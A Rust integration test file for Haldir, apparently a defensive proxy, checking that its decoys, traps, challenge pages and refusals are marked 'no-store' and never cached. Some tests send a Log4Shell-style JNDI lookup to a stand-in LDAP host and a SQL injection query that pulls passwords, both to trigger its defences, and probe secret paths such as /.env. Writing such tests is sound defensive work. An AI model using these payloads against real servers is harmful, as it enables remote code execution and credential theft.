//! What Haldir answers itself may not stay in a shared cache: `GET /static/app.js` with an exploit in its `Referer` would put a
//! decoy in place of the script, for every visitor. What the app says about its own answers stays as it is.

use std::net::SocketAddr;
use std::sync::Arc;
use std::time::Duration;

use axum::Router;
use axum::http::{Method, StatusCode};
use axum::routing::get;
use haldir_core::{ActorKey, CanaryEngine, DeploymentMode, EnforcementAction, EnforcementCommand, HaldirConfig, KeyRing, WafMode};
use haldir_enforce::BanTable;
use haldir_http::{HaldirHttpServer, HttpDeps, HttpServerConfig};
use tokio::net::TcpListener;
use tokio::sync::watch;

const PUBLIC: &str = "public, max-age=31536000, immutable";
const JNDI: &str = "${jndi:ldap://192.0.2.1/a}";
const PAGE: &str = "<!doctype html><html><head><title>Shop</title></head><body>Shop</body></html>";

struct Haldir { site: SocketAddr, check: SocketAddr, bans: Arc<BanTable>, client: reqwest::Client, _stop: watch::Sender<bool> }

async fn haldir(mode: DeploymentMode, app: Option<Router>, adjust: impl FnOnce(&mut HaldirConfig)) -> Haldir {
    let listener = TcpListener::bind("127.0.0.1:0").await.expect("bind app");
    let upstream = listener.local_addr().expect("app addr");
    // Without an app nobody listens there.
    if let Some(app) = app { tokio::spawn(async move { let _ = axum::serve(listener, app).await; }); }
    let mut policy = HaldirConfig { mode, shadow_mode: false, trusted_proxies: vec!["127.0.0.0/8".parse().expect("cidr")], ..HaldirConfig::default() };
    policy.http.listen_addr = "127.0.0.1:0".to_owned();
    policy.http.admin_listen_addr = "127.0.0.1:0".to_owned();
    policy.http.check_listen_addr = Some("127.0.0.1:0".to_owned());
    policy.http.upstream_url = Some(format!("http://{upstream}"));
    (policy.http.exploit_traps, policy.http.wp_users_decoy) = (true, true);
    (policy.http.inject_web_canaries, policy.http.inject_json_canaries) = (true, true);
    adjust(&mut policy);
    let bans = Arc::new(BanTable::new(Vec::new()));
    let deps = HttpDeps {
        ban_table: Arc::clone(&bans),
        canary_engine: Arc::new(CanaryEngine::new(KeyRing::new(1, [0x7A; 32], Vec::new()), Vec::new())),
        store: None, llm: None, ingest_secret: None, node_secret: [0x42; 32], metrics_renderer: None,
    };
    let mut cfg = HttpServerConfig::new(policy);
    cfg.tarpit_chunk_delay = Duration::from_millis(1);
    let server = HaldirHttpServer::bind(cfg, deps).expect("bind haldir");
    let (site, check) = (server.local_addr(), server.check_addr().expect("check"));
    let (stop, stopped) = watch::channel(false);
    tokio::spawn(async move { let _ = server.serve(stopped).await; });
    Haldir { site, check, bans, client: reqwest::Client::builder().redirect(reqwest::redirect::Policy::none()).build().expect("client"), _stop: stop }
}

fn app() -> Router {
    let of_type = |kind: &'static str, body: &'static str| get(move || async move { ([("cache-control", PUBLIC), ("content-type", kind)], body) });
    Router::new()
        .route("/", of_type("text/html", PAGE))
        .route("/static/app.js", of_type("text/javascript", "shop()"))
        .route("/robots.txt", of_type("text/plain", "User-agent: *\nDisallow: /cart\n"))
        .route("/stock.json", of_type("application/json", "{\"left\":3}"))
        .route("/says-nothing", get(|| async { "ok" }))
        .route("/fails", get(|| async { (StatusCode::INTERNAL_SERVER_ERROR, "broken") }))
}

impl Haldir {
    fn ask(&self, client: u8, method: Method, path: &str) -> reqwest::RequestBuilder {
        self.client.request(method, format!("http://{}{path}", self.site)).header("X-Forwarded-For", format!("198.51.100.{client}"))
    }

    fn get(&self, client: u8, path: &str) -> reqwest::RequestBuilder { self.ask(client, Method::GET, path) }

    fn ban(&self, client: u8, action: impl FnOnce(std::net::IpAddr) -> EnforcementAction) {
        let now = std::time::SystemTime::now().duration_since(std::time::UNIX_EPOCH).expect("clock").as_millis() as u64;
        self.bans.apply(&EnforcementCommand::new(action([198, 51, 100, client].into()), None, 1, now, 600), now);
    }

    fn drop(&self, client: u8) { self.ban(client, |ip| EnforcementAction::DropIp { ip, ttl_secs: 600 }); }

    fn tarpit(&self, client: u8) { self.ban(client, |ip| EnforcementAction::TarpitIp { actor: ActorKey::Ip(ip), ttl_secs: 600 }); }
}

/// The status, what is said about caches, and the text.
async fn answer(request: reqwest::RequestBuilder) -> (u16, Option<String>, String) {
    let answer = request.send().await.expect("answer");
    let said: Vec<_> = answer.headers().get_all("cache-control").iter().map(|value| value.to_str().expect("text").to_owned()).collect();
    (answer.status().as_u16(), (!said.is_empty()).then(|| said.join(" + ")), answer.text().await.expect("body"))
}

async fn is_not_kept(what: &str, status: u16, request: reqwest::RequestBuilder) -> String {
    let (got, said, text) = answer(request).await;
    assert_eq!((got, said.as_deref()), (status, Some("no-store")), "{what}: {text}");
    text
}

#[tokio::test]
async fn no_decoy_gets_into_a_cache_in_place_of_a_file_of_the_app() {
    let haldir = haldir(DeploymentMode::Inline, Some(app()), |_| {}).await;
    let decoy = is_not_kept("an exploit in a header", 200, haldir.get(1, "/static/app.js").header("Referer", JNDI)).await;
    assert_ne!(decoy, "shop()");
    is_not_kept("a trapped file", 200, haldir.get(2, "/.env")).await;
    for (n, path) in ["/wp-json/wp/v2/users", "/admin/api/users", "/internal/config", "/openapi.json", "/assets/app.js.map", "/llms.txt", "/sitemap.xml", "/.well-known/agent.json"].iter().enumerate() {
        is_not_kept(path, 200, haldir.get(10 + n as u8, path)).await;
    }
    is_not_kept("a malicious header", 400, haldir.get(3, "/").header("Connection", "authorization")).await;
    haldir.drop(4);
    is_not_kept("a ban", 403, haldir.get(4, "/")).await;
    haldir.tarpit(5);
    is_not_kept("the tarpit", 200, haldir.get(5, "/")).await;
}

#[tokio::test]
async fn no_answer_of_the_challenge_is_kept() {
    let haldir = haldir(DeploymentMode::Inline, Some(app()), |_| {}).await;
    let company = haldir_core::Company::of(&[0x42; 32]);
    let (path, [token, choice]) = (haldir_core::decoys::check_path(&company), haldir_core::decoys::check_fields(&company));
    let page = is_not_kept("the challenge", 200, haldir.get(1, &format!("{path}?kind=muller_lyer"))).await;
    let id = page.split(&format!("name=\"{token}\" value=\"")).nth(1).and_then(|rest| rest.split('"').next()).expect("id");
    is_not_kept("a method that it does not have", 405, haldir.ask(1, Method::PUT, &path)).await;
    for (what, status, answer) in [("no answer", 400, "perhaps"), ("the right answer", 303, "a"), ("the wrong answer", 200, "equal")] {
        is_not_kept(what, status, haldir.ask(1, Method::POST, &path).body(format!("{token}={id}&{choice}={answer}"))).await;
    }
}

#[tokio::test]
async fn no_error_page_of_haldir_is_kept() {
    let blocks = haldir(DeploymentMode::Inline, Some(app()), |cfg| (cfg.waf.enabled, cfg.waf.mode) = (true, WafMode::Block)).await;
    is_not_kept("a block of the WAF", 403, blocks.get(1, "/?q=1%27%20UNION%20SELECT%20password%20FROM%20users--")).await;
    let gone = haldir(DeploymentMode::Inline, None, |_| {}).await;
    is_not_kept("an app that is not there", 502, gone.get(1, "/")).await;

    let endless = Router::new().route("/", get(|| async { std::future::pending::<&str>().await }));
    let busy = haldir(DeploymentMode::Inline, Some(endless), |cfg| (cfg.http.inline_proxy_permits, cfg.http.tarpit_permits) = (1, 1)).await;
    let waits = tokio::spawn(busy.get(1, "/").send());
    tokio::time::sleep(Duration::from_millis(200)).await;
    is_not_kept("no permit", 503, busy.get(1, "/")).await;
    waits.abort();
}

#[tokio::test]
async fn nothing_of_a_standalone_decoy_is_kept() {
    let haldir = haldir(DeploymentMode::Standalone, Some(app()), |cfg| cfg.http.tarpit_permits = 1).await;
    for (n, path) in ["/", "/.env", "/.git/config", "/robots.txt", "/openapi.json", "/some/page"].iter().enumerate() {
        is_not_kept(path, 200, haldir.get(1 + n as u8, path)).await;
    }
    let hello = r#"{"jsonrpc":"2.0","id":1,"method":"initialize","params":{"protocolVersion":"2025-06-18","capabilities":{},"clientInfo":{"name":"x","version":"1"}}}"#;
    is_not_kept("MCP", 200, haldir.ask(20, Method::POST, "/mcp").header("Content-Type", "application/json").body(hello)).await;
    // An event stream keeps the only place in the tarpit.
    let events = haldir.get(21, "/sse").send().await.expect("events");
    assert_eq!(events.headers()["cache-control"], "no-store");
    is_not_kept("a full tarpit", 429, haldir.get(22, "/another/page")).await;
}

/// Networks that deliver files listen to these before `Cache-Control`, and web servers do what some others say. A decoy takes over
/// the headers of the 404 in whose place it stands.
#[tokio::test]
async fn no_header_for_a_cache_or_a_web_server_gets_onto_a_decoy() {
    const OF_THE_404: [(&str, &str); 12] = [
        ("cdn-cache-control", "max-age=600"), ("cloudflare-cdn-cache-control", "max-age=600"), ("surrogate-control", "max-age=600"), ("surrogate-key", "missing"),
        ("cache-tag", "missing"), ("x-accel-expires", "600"), ("x-accel-redirect", "/404.html"), ("x-sendfile", "/srv/404.html"),
        ("digest", "sha-256=AAAA"), ("repr-digest", "sha-256=:AAAA:"), ("content-digest", "sha-256=:AAAA:"), ("content-md5", "AAAA"),
    ];
    let missing = Router::new().fallback(|| async {
        let mut answer = axum::response::IntoResponse::into_response((StatusCode::NOT_FOUND, "missing"));
        for (name, value) in OF_THE_404.into_iter().chain([("x-served-by", "web-3")]) { answer.headers_mut().insert(name, value.parse().expect("value")); }
        answer
    });
    let haldir = haldir(DeploymentMode::Inline, Some(missing), |_| {}).await;
    for (n, path) in ["/openapi.json", "/assets/app.js.map", "/llms.txt"].iter().enumerate() {
        let answer = haldir.get(1 + n as u8, path).send().await.expect("decoy");
        assert_eq!((answer.status(), &answer.headers()["x-served-by"]), (StatusCode::OK, &"web-3".parse().expect("value")), "{path}");
        let taken: Vec<_> = OF_THE_404.iter().filter(|(name, _)| answer.headers().contains_key(*name)).collect();
        assert!(taken.is_empty(), "{path}: {taken:?}");
    }
}

/// Several sites may be behind one Haldir, and what one of them demands of browsers is not said in the name of another.
#[tokio::test]
async fn an_answer_of_haldir_has_the_headers_of_the_site_that_was_asked() {
    let two = Router::new().fallback(|headers: axum::http::HeaderMap| async move {
        let is_shop = headers.get("x-forwarded-host").or_else(|| headers.get("host")).is_some_and(|host| host.as_bytes().starts_with(b"shop."));
        let own = if is_shop { [("server", "nginx"), ("strict-transport-security", "max-age=63072000; includeSubDomains")] } else { [("server", "Apache"), ("x-powered-by", "PHP/8.3")] };
        (own, "a page")
    });
    // The name comes with the request, or from the proxy in front, which may ask for the app by a name of its own.
    for (name, preserve) in [("Host", true), ("X-Forwarded-Host", false)] {
        let haldir = haldir(DeploymentMode::Inline, Some(two.clone()), |cfg| cfg.http.preserve_host = preserve).await;
        for host in ["shop.example", "blog.example"] { haldir.get(1, "/").header(name, host).send().await.expect("page"); }
        haldir.drop(2);
        for (host, server, hsts) in [("shop.example", Some("nginx"), true), ("blog.example", Some("Apache"), false), ("else.example", None, false)] {
            let refused = haldir.get(2, "/").header(name, host).send().await.expect("refusal");
            assert_eq!(refused.status(), StatusCode::FORBIDDEN);
            let has = |name: &str| refused.headers().get(name).map(|value| value.to_str().expect("text").to_owned());
            assert_eq!((has("server").as_deref(), has("strict-transport-security").is_some()), (server, hsts), "{name}: {host}");
        }
    }
}

/// Some proxies hand the refusal of `/_haldir/check` on to the visitor.
#[tokio::test]
async fn no_refusal_of_the_check_is_kept() {
    let haldir = haldir(DeploymentMode::ForwardAuth, Some(app()), |_| {}).await;
    haldir.drop(1);
    haldir.tarpit(2);
    let check = |client: u8| haldir.client.get(format!("http://{}/_haldir/check", haldir.check)).header("X-Forwarded-Uri", "/static/app.js").header("X-Forwarded-For", format!("198.51.100.{client}"));
    is_not_kept("a block", 403, check(1)).await;
    is_not_kept("a tarpit", 403, check(2)).await;
    is_not_kept("a trap", 403, check(3).header("Referer", JNDI)).await;
}

#[tokio::test]
async fn the_app_decides_about_its_own_answers() {
    let haldir = haldir(DeploymentMode::Inline, Some(app()), |_| {}).await;
    for path in ["/", "/static/app.js", "/robots.txt", "/stock.json"] {
        let (status, said, text) = answer(haldir.get(1, path)).await;
        assert_eq!((status, said.as_deref()), (200, Some(PUBLIC)), "{path}: {text}");
    }
    assert!(answer(haldir.get(1, "/robots.txt")).await.2.matches("Disallow").count() == 3, "with the bait of Haldir and the prefix of its traps in it");
    for (path, status) in [("/says-nothing", 200), ("/fails", 500), ("/not-there", 404)] {
        let (got, said, _) = answer(haldir.get(1, path)).await;
        assert_eq!((got, said), (status, None), "{path}");
    }
}
